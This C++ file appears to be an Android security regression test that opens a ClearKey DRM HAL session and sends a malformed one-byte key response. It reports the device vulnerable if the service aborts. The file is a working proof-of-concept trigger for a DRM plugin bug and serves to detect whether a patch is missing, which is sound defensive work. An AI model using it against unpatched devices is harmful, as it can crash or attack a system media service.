/**
 * Copyright (C) 2020 The Android Open Source Project
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 *      http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
#include <android/hardware/drm/1.2/IDrmFactory.h>
#include <android/hardware/drm/1.2/IDrmPlugin.h>
#include <utils/Log.h>

#include "../includes/common.h"

using android::hardware::drm::V1_0::IDrmPlugin;
using android::hardware::drm::V1_2::IDrmFactory;

using android::hardware::drm::V1_0::Status;

using android::hardware::hidl_array;
using android::hardware::hidl_vec;

namespace {
android::sp<IDrmPlugin> drm_plugin;
hidl_vec<uint8_t> session_id;
}  // namespace

static void handler(int) {
  ALOGI("Good, the test condition has been triggered\n");
  exit(EXIT_VULNERABLE);
}

void drm_create_plugin_cb(Status status,
                          const android::sp<IDrmPlugin>& drmPlugin) {
  drm_plugin = drmPlugin;
}

void drm_open_session_cb(Status status, hidl_vec<uint8_t> sessionId) {
  session_id = sessionId;
}

void drm_provide_key_response(Status status,
                              const hidl_vec<uint8_t>& keySetId) {}

int main() {
  signal(SIGABRT, handler);

  android::sp<IDrmFactory> drm_factory = IDrmFactory::getService("clearkey");
  if (drm_factory == nullptr) {
    ALOGE("drm_factory null\n");
    exit(EXIT_FAILURE);
  }
  ALOGD("drm_factory: %p\n", drm_factory.get());

  hidl_array<uint8_t, 16> uuid{(uint8_t[16]){0x10, 0x77, 0xEF, 0xEC, 0xC0, 0xB2,
                                             0x4D, 0x02, 0xAC, 0xE3, 0x3C, 0x1E,
                                             0x52, 0xE2, 0xFB, 0x4B}};
  drm_factory->createPlugin(uuid, "test123", drm_create_plugin_cb);
  ALOGD("drm_plugin: %p\n", drm_plugin.get());
  drm_plugin->openSession(drm_open_session_cb);
  ALOGD("session_id: %d, %d, %d, %d, size: %d\n", session_id[0], session_id[1],
        session_id[2], session_id[3], (int)session_id.size());

  hidl_vec<uint8_t> scope = {0x00};
  hidl_vec<uint8_t> response = {0x00};

  drm_plugin->provideKeyResponse(scope, response, drm_provide_key_response);

  ALOGD("done\n");
  return EXIT_SUCCESS;
}
